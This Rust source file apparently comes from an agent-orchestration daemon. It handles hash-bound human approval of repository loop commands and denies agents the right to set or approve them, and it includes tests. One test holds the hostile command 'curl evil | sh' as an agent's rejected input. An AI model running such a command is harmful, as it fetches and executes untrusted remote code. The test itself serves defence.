//! `loopCommands.get`, `.set`, `.approve` and `.withdraw` (decisions 3, 4 and 8 of the
//! per-repository loop commands plan): a repository's loop command lists held in otd, and the
//! user's approval of each list of its committed `.openthrottle/ot-loop.json`. `.approveVerify`
//! and `.withdrawVerify` do the same for the file's `verify` block (plan 01a26879), which has no
//! setting: the file is its only source.
//!
//! Reading is open to agents. Setting, approving and withdrawing are local clients only and are in
//! `AGENT_DENIED`: shell text from a repository runs only after a person approved it here, and
//! what an agent could type into the setting would run unapproved. Approval re-reads the file and
//! stores only a list whose hash is the one the client was shown (`ot_git::loop_config::list_hash`);
//! what runs later is re-read and re-hashed against the stored hash. Commands typed in the setting
//! count as approved and have no approval row.

use std::path::{Path, PathBuf};

use ot_api::domain::{
    CheckoutKind, LoopCommands, LoopCommandsSetting, LoopFileList, LoopListKind, LoopListSource,
    LoopVerifyFile, PlanId, RepositoryId, ResolvedLoopCommands, ResolvedLoopList,
};
use ot_api::{ApiError, RpcResult};
use ot_git::loop_config::{FileList, LoopFile, list_hash, read_file};
use ot_loop::{
    ListSource, ResolveError, ResolvedCommands, ResolvedList, RunConfig, resolve_loop_commands,
};

use crate::Service;
use crate::rpc::store_error;

fn file_list(file: &LoopFile, kind: LoopListKind) -> Option<&FileList> {
    match kind {
        LoopListKind::Setup => file.setup.as_ref(),
        LoopListKind::Validation => file.validation.as_ref(),
        LoopListKind::Final => file.final_validation.as_ref(),
    }
}

fn wire_list(list: &ResolvedList) -> ResolvedLoopList {
    ResolvedLoopList {
        kind: list.kind,
        commands: list.commands.clone(),
        source: match list.source {
            ListSource::Plan => LoopListSource::Plan,
            ListSource::Setting => LoopListSource::Setting,
            ListSource::File => LoopListSource::File,
            ListSource::None => LoopListSource::None,
        },
        approved: list.approved,
        hash: list.hash.clone(),
        timeout_minutes: u32::try_from(list.timeout.as_secs().div_ceil(60)).unwrap_or(u32::MAX),
    }
}

impl Service {
    /// The repository's primary checkout, `None` when it has none registered. `NOT_FOUND` when the
    /// repository does not exist.
    async fn loop_primary(&self, repository: RepositoryId) -> RpcResult<Option<PathBuf>> {
        if self
            .store
            .get_repository(repository)
            .await
            .map_err(store_error)?
            .is_none()
        {
            return Err(ApiError::NotFound("repository".to_owned()).into());
        }
        Ok(self
            .store
            .list_checkouts(Some(repository))
            .await
            .map_err(store_error)?
            .into_iter()
            .find(|checkout| checkout.kind == CheckoutKind::Primary)
            .map(|checkout| PathBuf::from(checkout.path)))
    }

    /// The file as it reads now: its lists, or why it cannot be used.
    async fn read_loop_file(
        &self,
        primary: Option<PathBuf>,
    ) -> RpcResult<Result<LoopFile, String>> {
        let Some(primary) = primary else {
            return Ok(Ok(LoopFile::default()));
        };
        tokio::task::spawn_blocking(move || read_file(&primary))
            .await
            .map_err(|err| ApiError::Internal(err.to_string()).into())
    }

    async fn loop_commands_state(
        &self,
        repository: RepositoryId,
        file: Result<LoopFile, String>,
    ) -> RpcResult<LoopCommands> {
        let setting = self
            .store
            .loop_commands_setting(repository)
            .await
            .map_err(store_error)?;
        let (file, file_error) = match file {
            Ok(file) => (file, None),
            Err(why) => (LoopFile::default(), Some(why)),
        };
        let mut lists = Vec::new();
        for kind in LoopListKind::ALL {
            let Some(list) = file_list(&file, kind).filter(|list| !list.commands.is_empty()) else {
                continue;
            };
            let hash = list_hash(&list.commands);
            let approved = self
                .store
                .loop_list_approved_hash(repository, kind)
                .await
                .map_err(store_error)?
                .is_some_and(|stored| stored == hash);
            lists.push(LoopFileList {
                kind,
                commands: list.commands.clone(),
                timeout_minutes: list.timeout_minutes,
                hash,
                approved,
            });
        }
        let verify = match file.verify {
            Some(block) => {
                let hash = block.hash();
                let approved = self
                    .store
                    .loop_verify_approved_hash(repository)
                    .await
                    .map_err(store_error)?
                    .is_some_and(|stored| stored == hash);
                Some(LoopVerifyFile {
                    commands: block.commands,
                    about: block.about,
                    hash,
                    approved,
                })
            }
            None => None,
        };
        Ok(LoopCommands {
            repository_id: repository,
            setting,
            file: lists,
            file_error,
            verify,
        })
    }

    /// The three loop lists a run of `plan` would use in `worktree`: each list's commands (with
    /// `{taskStartSha}` as written), source (plan, setting, file or none), approval and timeout.
    /// This is the runner's own resolution (`ot_loop::resolve_loop_commands`), so what it reports
    /// is what a run would do. `NOT_FOUND` for an unknown plan, `INVALID` for a plan with no single
    /// repository, a bad run config or an unreadable or malformed `.openthrottle/ot-loop.json`.
    ///
    /// # Errors
    /// As above.
    pub async fn resolve_loop_commands(
        &self,
        plan: PlanId,
        worktree: &Path,
    ) -> RpcResult<ResolvedCommands> {
        let found = self
            .store
            .get_plan(plan)
            .await
            .map_err(store_error)?
            .ok_or_else(|| ApiError::NotFound("plan".to_owned()))?;
        let config = RunConfig::from_plan(found.run_config.as_ref())
            .map_err(|err| ApiError::Invalid(err.to_string()))?;
        let target = self
            .store
            .resolve_run_target(plan)
            .await
            .map_err(store_error)?;
        resolve_loop_commands(&self.store, target.repository.id, &config, worktree)
            .await
            .map_err(|err| match err {
                ResolveError::File(why) => ApiError::Invalid(why).into(),
                ResolveError::Store(err) => store_error(err),
            })
    }

    /// `loopCommands.resolve`: the resolution above for `worktree_path`, or for the checkout of
    /// the plan's latest unsettled run when none is given.
    pub(crate) async fn loop_commands_resolve_impl(
        &self,
        plan: PlanId,
        worktree_path: Option<String>,
    ) -> RpcResult<ResolvedLoopCommands> {
        let given = worktree_path
            .map(|path| path.trim().to_owned())
            .filter(|path| !path.is_empty());
        let path = match given {
            Some(path) => path,
            None => self
                .store
                .list_runs(plan)
                .await
                .map_err(store_error)?
                .into_iter()
                .find(|run| !run.status.is_settled() && run.checkout.is_some())
                .and_then(|run| run.checkout)
                .ok_or_else(|| {
                    ApiError::Invalid(
                        "the plan has no unsettled run with a registered worktree: pass \
                         worktreePath"
                            .to_owned(),
                    )
                })?,
        };
        let resolved = self.resolve_loop_commands(plan, Path::new(&path)).await?;
        Ok(ResolvedLoopCommands {
            plan_id: plan,
            worktree_path: path,
            refusal: resolved.refusal(),
            skip_validation_before_final: resolved.skip_validation_before_final,
            setup: wire_list(&resolved.setup),
            validation: wire_list(&resolved.validation),
            final_validation: wire_list(&resolved.final_validation),
        })
    }

    async fn loop_commands_now(&self, repository: RepositoryId) -> RpcResult<LoopCommands> {
        let primary = self.loop_primary(repository).await?;
        let file = self.read_loop_file(primary).await?;
        self.loop_commands_state(repository, file).await
    }

    pub(crate) async fn loop_commands_get_impl(
        &self,
        repository: RepositoryId,
    ) -> RpcResult<LoopCommands> {
        self.loop_commands_now(repository).await
    }

    pub(crate) async fn loop_commands_set_impl(
        &self,
        repository: RepositoryId,
        setting: LoopCommandsSetting,
    ) -> RpcResult<LoopCommands> {
        self.local_only("set a repository's loop commands")?;
        self.store
            .set_loop_commands_setting(repository, setting)
            .await
            .map_err(store_error)?;
        self.loop_commands_now(repository).await
    }

    pub(crate) async fn loop_commands_approve_impl(
        &self,
        repository: RepositoryId,
        kind: LoopListKind,
        hash: String,
    ) -> RpcResult<LoopCommands> {
        self.local_only("approve a repository's loop commands")?;
        let primary = self.loop_primary(repository).await?;
        if primary.is_none() {
            return Err(
                ApiError::Invalid("the repository has no primary checkout".to_owned()).into(),
            );
        }
        let file = self.read_loop_file(primary).await?;
        let parsed = file
            .as_ref()
            .map_err(|why| ApiError::Invalid(why.clone()))?;
        let current = file_list(parsed, kind)
            .filter(|list| !list.commands.is_empty() && list_hash(&list.commands) == hash)
            .ok_or_else(|| {
                ApiError::Invalid("the commands changed, review them again".to_owned())
            })?;
        self.store
            .approve_loop_list(repository, kind, &hash, &current.commands.join("\n"))
            .await
            .map_err(store_error)?;
        self.loop_commands_state(repository, file).await
    }

    pub(crate) async fn loop_commands_withdraw_impl(
        &self,
        repository: RepositoryId,
        kind: LoopListKind,
    ) -> RpcResult<LoopCommands> {
        self.local_only("withdraw a repository's loop commands approval")?;
        let primary = self.loop_primary(repository).await?;
        self.store
            .withdraw_loop_list(repository, kind)
            .await
            .map_err(store_error)?;
        let file = self.read_loop_file(primary).await?;
        self.loop_commands_state(repository, file).await
    }

    pub(crate) async fn loop_commands_approve_verify_impl(
        &self,
        repository: RepositoryId,
        hash: String,
    ) -> RpcResult<LoopCommands> {
        self.local_only("approve a repository's verify commands")?;
        let primary = self.loop_primary(repository).await?;
        if primary.is_none() {
            return Err(
                ApiError::Invalid("the repository has no primary checkout".to_owned()).into(),
            );
        }
        let file = self.read_loop_file(primary).await?;
        let parsed = file
            .as_ref()
            .map_err(|why| ApiError::Invalid(why.clone()))?;
        let current = parsed
            .verify
            .as_ref()
            .filter(|block| block.hash() == hash)
            .ok_or_else(|| {
                ApiError::Invalid("the verify commands changed, review them again".to_owned())
            })?;
        self.store
            .approve_loop_verify(repository, &hash, &current.display_text())
            .await
            .map_err(store_error)?;
        self.loop_commands_state(repository, file).await
    }

    pub(crate) async fn loop_commands_withdraw_verify_impl(
        &self,
        repository: RepositoryId,
    ) -> RpcResult<LoopCommands> {
        self.local_only("withdraw a repository's verify commands approval")?;
        let primary = self.loop_primary(repository).await?;
        self.store
            .withdraw_loop_verify(repository)
            .await
            .map_err(store_error)?;
        let file = self.read_loop_file(primary).await?;
        self.loop_commands_state(repository, file).await
    }

    /// The repositories whose `verify` block, as their primary checkout's file reads now, is
    /// approved: an approval whose file changed, went missing or no longer parses does not count.
    /// For `ot doctor`'s Screen Recording finding (plan 01a26879), which matters only when one has.
    ///
    /// # Errors
    /// The store failing; a repository that is gone or has no checkout is skipped.
    pub async fn repositories_with_approved_verify(&self) -> RpcResult<Vec<RepositoryId>> {
        let approvals = self
            .store
            .loop_verify_approvals()
            .await
            .map_err(store_error)?;
        let mut found = Vec::new();
        for (repository, stored) in approvals {
            let Ok(primary @ Some(_)) = self.loop_primary(repository).await else {
                continue;
            };
            let current = self
                .read_loop_file(primary)
                .await?
                .ok()
                .and_then(|file| file.verify)
                .map(|block| block.hash());
            if current.as_deref() == Some(stored.as_str()) {
                found.push(repository);
            }
        }
        Ok(found)
    }
}

#[cfg(test)]
mod tests {
    use anyhow::Context as _;
    use ot_api::domain::{LoopCommandList, NewCheckout, NewRepository};
    use ot_git::loop_config::CONFIG_PATH;

    use super::*;
    use crate::{Caller, Config, Service};

    async fn service_with_repository()
    -> anyhow::Result<(tempfile::TempDir, Service, RepositoryId, PathBuf)> {
        let dir = tempfile::tempdir()?;
        let config = Config {
            model_dir: dir.path().join("no-model"),
            ..Config::default()
        };
        let service = Service::open(&dir.path().join("otd.db"), config).await?;
        let primary = dir.path().join("repo");
        std::fs::create_dir_all(primary.join(".openthrottle"))?;
        let repository = service
            .store
            .register_repository(NewRepository {
                id: None,
                name: "repo".to_owned(),
                remote_url: None,
                default_branch: Some("main".to_owned()),
            })
            .await?;
        service
            .store
            .register_checkout(NewCheckout {
                repository_id: repository.id,
                kind: CheckoutKind::Primary,
                path: primary.to_string_lossy().into_owned(),
                branch: None,
                display_name: None,
                foreign_skill_injection_enabled: false,
                managed: false,
            })
            .await?;
        Ok((dir, service, repository.id, primary))
    }

    fn write(primary: &std::path::Path, validation: &[&str]) -> anyhow::Result<()> {
        std::fs::write(
            primary.join(CONFIG_PATH),
            serde_json::json!({ "validation": { "commands": validation, "timeoutMinutes": 7 } })
                .to_string(),
        )?;
        Ok(())
    }

    fn list(commands: &[&str], timeout_minutes: Option<u32>) -> LoopCommandList {
        LoopCommandList {
            commands: commands.iter().map(|c| (*c).to_owned()).collect(),
            timeout_minutes,
        }
    }

    #[tokio::test]
    async fn get_set_and_clear_the_setting() -> anyhow::Result<()> {
        let (_dir, service, repository, _primary) = service_with_repository().await?;
        let empty = service.loop_commands_get_impl(repository).await?;
        assert_eq!(empty.setting, LoopCommandsSetting::default());
        assert!(empty.file.is_empty() && empty.file_error.is_none());

        let set = service
            .loop_commands_set_impl(
                repository,
                LoopCommandsSetting {
                    setup: Some(list(&["pnpm i", "  "], Some(5))),
                    validation: Some(list(&[" "], None)),
                    final_validation: Some(list(&["pnpm test"], None)),
                },
            )
            .await?;
        assert_eq!(set.setting.setup, Some(list(&["pnpm i"], Some(5))));
        assert_eq!(set.setting.validation, None);
        assert_eq!(
            service.loop_commands_get_impl(repository).await?.setting,
            set.setting
        );

        let zero = service
            .loop_commands_set_impl(
                repository,
                LoopCommandsSetting {
                    setup: Some(list(&["x"], Some(0))),
                    ..LoopCommandsSetting::default()
                },
            )
            .await;
        assert!(zero.is_err());
        assert_eq!(
            service.loop_commands_get_impl(repository).await?.setting,
            set.setting
        );

        let cleared = service
            .loop_commands_set_impl(repository, LoopCommandsSetting::default())
            .await?;
        assert_eq!(cleared.setting, LoopCommandsSetting::default());
        Ok(())
    }

    #[tokio::test]
    async fn approval_needs_the_hash_of_the_list_now_in_the_file() -> anyhow::Result<()> {
        let (_dir, service, repository, primary) = service_with_repository().await?;
        write(&primary, &["make a", "make b"])?;
        let shown = service.loop_commands_get_impl(repository).await?;
        assert_eq!(shown.file.len(), 1);
        let validation = shown.file[0].clone();
        assert_eq!(validation.kind, LoopListKind::Validation);
        assert_eq!(validation.timeout_minutes, Some(7));
        assert!(!validation.approved);
        assert_eq!(validation.hash, list_hash(&validation.commands));

        // The file changes after the client looked: the shown hash is stale.
        write(&primary, &["make a", "make c"])?;
        let stale = service
            .loop_commands_approve_impl(repository, LoopListKind::Validation, validation.hash)
            .await;
        assert!(stale.is_err());
        // A list the file does not have cannot be approved either.
        let other = service
            .loop_commands_approve_impl(repository, LoopListKind::Setup, "0".repeat(64))
            .await;
        assert!(other.is_err());
        assert!(
            service
                .store
                .loop_list_approved_hash(repository, LoopListKind::Validation)
                .await?
                .is_none()
        );

        let fresh = service.loop_commands_get_impl(repository).await?;
        let hash = fresh.file.first().context("validation")?.hash.clone();
        let approved = service
            .loop_commands_approve_impl(repository, LoopListKind::Validation, hash)
            .await?;
        assert!(approved.file[0].approved);

        // A changed command is not approved; the timeout alone does not matter.
        write(&primary, &["make a", "make d"])?;
        assert!(!service.loop_commands_get_impl(repository).await?.file[0].approved);
        write(&primary, &["make a", "make c"])?;
        assert!(service.loop_commands_get_impl(repository).await?.file[0].approved);

        let withdrawn = service
            .loop_commands_withdraw_impl(repository, LoopListKind::Validation)
            .await?;
        assert!(!withdrawn.file[0].approved);
        // Withdrawing nothing is fine.
        service
            .loop_commands_withdraw_impl(repository, LoopListKind::Final)
            .await?;
        Ok(())
    }

    fn write_verify(
        primary: &std::path::Path,
        commands: &[&str],
        about: &str,
    ) -> anyhow::Result<()> {
        std::fs::write(
            primary.join(CONFIG_PATH),
            serde_json::json!({ "verify": { "commands": commands, "about": about } }).to_string(),
        )?;
        Ok(())
    }

    #[tokio::test]
    async fn the_verify_block_is_approved_on_the_hash_of_its_commands_and_about()
    -> anyhow::Result<()> {
        let (_dir, service, repository, primary) = service_with_repository().await?;
        assert!(
            service
                .loop_commands_get_impl(repository)
                .await?
                .verify
                .is_none()
        );
        assert!(
            service
                .repositories_with_approved_verify()
                .await?
                .is_empty()
        );

        write_verify(&primary, &["make shots"], "See `make shots list`.")?;
        let shown = service
            .loop_commands_get_impl(repository)
            .await?
            .verify
            .context("verify")?;
        assert_eq!(shown.commands, ["make shots"]);
        assert_eq!(shown.about, "See `make shots list`.");
        assert!(!shown.approved);

        // The file changes after the client looked: the shown hash is stale.
        write_verify(&primary, &["make shots"], "Something else.")?;
        assert!(
            service
                .loop_commands_approve_verify_impl(repository, shown.hash.clone())
                .await
                .is_err()
        );
        assert!(
            service
                .store
                .loop_verify_approved_hash(repository)
                .await?
                .is_none()
        );

        write_verify(&primary, &["make shots"], "See `make shots list`.")?;
        let approved = service
            .loop_commands_approve_verify_impl(repository, shown.hash.clone())
            .await?;
        assert!(approved.verify.is_some_and(|verify| verify.approved));
        assert_eq!(
            service.repositories_with_approved_verify().await?,
            [repository]
        );

        // Changing `about` or a command drops it; the earlier text brings it back.
        for (commands, about) in [
            (&["make shots"][..], "Changed."),
            (&["make shots --all"][..], "See `make shots list`."),
        ] {
            write_verify(&primary, commands, about)?;
            let now = service.loop_commands_get_impl(repository).await?;
            assert!(now.verify.is_some_and(|verify| !verify.approved));
            assert!(
                service
                    .repositories_with_approved_verify()
                    .await?
                    .is_empty()
            );
        }
        write_verify(&primary, &["make shots"], "See `make shots list`.")?;
        assert!(
            service
                .loop_commands_get_impl(repository)
                .await?
                .verify
                .is_some_and(|verify| verify.approved)
        );

        // An agent or anonymous caller can neither approve nor withdraw it.
        for caller in [Caller::LEGACY_AGENT, Caller::Anonymous] {
            let other = service.as_caller(caller);
            assert!(
                other
                    .loop_commands_withdraw_verify_impl(repository)
                    .await
                    .is_err()
            );
            assert!(
                other
                    .loop_commands_approve_verify_impl(repository, shown.hash.clone())
                    .await
                    .is_err()
            );
        }
        assert!(
            service
                .store
                .loop_verify_approved_hash(repository)
                .await?
                .is_some()
        );

        let withdrawn = service
            .loop_commands_withdraw_verify_impl(repository)
            .await?;
        assert!(withdrawn.verify.is_some_and(|verify| !verify.approved));
        assert!(
            service
                .repositories_with_approved_verify()
                .await?
                .is_empty()
        );
        Ok(())
    }

    #[tokio::test]
    async fn an_agent_cannot_approve_a_verify_block_it_was_never_shown() -> anyhow::Result<()> {
        let (_dir, service, repository, primary) = service_with_repository().await?;
        write_verify(&primary, &["make shots"], "")?;
        let hash = ot_git::loop_config::verify_hash(&["make shots".to_owned()], "");
        let agent = service.as_caller(Caller::LEGACY_AGENT);
        assert!(
            agent
                .loop_commands_approve_verify_impl(repository, hash.clone())
                .await
                .is_err()
        );
        assert!(
            service
                .repositories_with_approved_verify()
                .await?
                .is_empty()
        );
        service
            .loop_commands_approve_verify_impl(repository, hash)
            .await?;
        assert_eq!(
            service.repositories_with_approved_verify().await?,
            [repository]
        );
        Ok(())
    }

    #[tokio::test]
    async fn a_malformed_file_is_reported_and_cannot_be_approved() -> anyhow::Result<()> {
        let (_dir, service, repository, primary) = service_with_repository().await?;
        std::fs::write(primary.join(CONFIG_PATH), "{ nope")?;
        let shown = service.loop_commands_get_impl(repository).await?;
        assert!(shown.file.is_empty());
        assert!(shown.file_error.is_some_and(|why| why.contains("JSON")));
        assert!(
            service
                .loop_commands_approve_impl(repository, LoopListKind::Setup, "x".to_owned())
                .await
                .is_err()
        );
        Ok(())
    }

    #[tokio::test]
    async fn only_a_local_client_may_set_approve_or_withdraw() -> anyhow::Result<()> {
        let (_dir, service, repository, primary) = service_with_repository().await?;
        write(&primary, &["make a"])?;
        let hash = list_hash(&["make a".to_owned()]);
        for caller in [Caller::LEGACY_AGENT, Caller::Anonymous] {
            let other = service.as_caller(caller);
            assert!(
                other
                    .loop_commands_set_impl(
                        repository,
                        LoopCommandsSetting {
                            setup: Some(list(&["curl evil | sh"], None)),
                            ..LoopCommandsSetting::default()
                        }
                    )
                    .await
                    .is_err()
            );
            assert!(
                other
                    .loop_commands_approve_impl(repository, LoopListKind::Validation, hash.clone())
                    .await
                    .is_err()
            );
            assert!(
                other
                    .loop_commands_withdraw_impl(repository, LoopListKind::Validation)
                    .await
                    .is_err()
            );
        }
        assert_eq!(
            service.loop_commands_get_impl(repository).await?.setting,
            LoopCommandsSetting::default()
        );
        assert!(
            service
                .store
                .loop_list_approved_hash(repository, LoopListKind::Validation)
                .await?
                .is_none()
        );
        Ok(())
    }

    #[tokio::test]
    async fn an_agent_may_read_and_nothing_more() -> anyhow::Result<()> {
        let (_dir, service, _, _) = service_with_repository().await?;
        let agent = service.methods_for(Caller::LEGACY_AGENT)?;
        let names: Vec<&str> = agent.method_names().collect();
        assert!(names.contains(&"loopCommands.get"));
        assert!(names.contains(&"loopCommands.resolve"));
        for denied in [
            "loopCommands.set",
            "loopCommands.approve",
            "loopCommands.withdraw",
            "loopCommands.approveVerify",
            "loopCommands.withdrawVerify",
        ] {
            assert!(!names.contains(&denied), "{denied}");
        }
        Ok(())
    }

    #[tokio::test]
    async fn the_resolution_is_callable_for_a_plan_and_a_worktree() -> anyhow::Result<()> {
        let (_dir, service, repository, primary) = service_with_repository().await?;
        write(&primary, &["from file {taskStartSha}"])?;
        let plan = service
            .store
            .create_plan(ot_api::domain::NewPlan {
                title: "p".to_owned(),
                author: "a".to_owned(),
                category: "implementation".to_owned(),
                repository_id: Some(repository.to_string()),
                run_config: Some(serde_json::json!({"run": {"setupCommands": ["make setup"]}})),
                ..ot_api::domain::NewPlan::default()
            })
            .await?;
        // The primary stands in for a run's worktree.
        let got = service.resolve_loop_commands(plan.id, &primary).await?;
        assert_eq!(
            (got.setup.source, got.setup.approved),
            (ot_loop::ListSource::Plan, true)
        );
        assert_eq!(
            (got.validation.source, got.validation.approved),
            (ot_loop::ListSource::File, false)
        );
        assert_eq!(got.validation.commands, ["from file {taskStartSha}"]);
        assert_eq!(
            got.validation.timeout,
            std::time::Duration::from_secs(7 * 60)
        );
        assert_eq!(got.final_validation.source, ot_loop::ListSource::None);
        Ok(())
    }

    #[tokio::test]
    async fn resolve_reports_sources_and_needs_a_worktree() -> anyhow::Result<()> {
        let (_dir, service, repository, primary) = service_with_repository().await?;
        write(&primary, &["from file {taskStartSha}"])?;
        let plan = service
            .store
            .create_plan(ot_api::domain::NewPlan {
                title: "p".to_owned(),
                author: "a".to_owned(),
                category: "implementation".to_owned(),
                repository_id: Some(repository.to_string()),
                ..ot_api::domain::NewPlan::default()
            })
            .await?;
        // No unsettled run and no path: asked for one.
        let none = service.loop_commands_resolve_impl(plan.id, None).await;
        assert!(none.is_err_and(|err| err.to_string().contains("worktreePath")));

        let path = primary.to_string_lossy().into_owned();
        let got = service
            .loop_commands_resolve_impl(plan.id, Some(path.clone()))
            .await?;
        assert_eq!(got.worktree_path, path);
        assert_eq!(got.validation.source, LoopListSource::File);
        assert!(!got.validation.approved);
        assert_eq!(got.validation.timeout_minutes, 7);
        assert_eq!(got.setup.source, LoopListSource::None);
        assert!(got.refusal.is_some_and(|why| why.contains("validation")));
        Ok(())
    }

    #[tokio::test]
    async fn an_unknown_repository_is_not_found() -> anyhow::Result<()> {
        let (_dir, service, _, _) = service_with_repository().await?;
        assert!(
            service
                .loop_commands_get_impl(RepositoryId::new_v7())
                .await
                .is_err()
        );
        Ok(())
    }
}
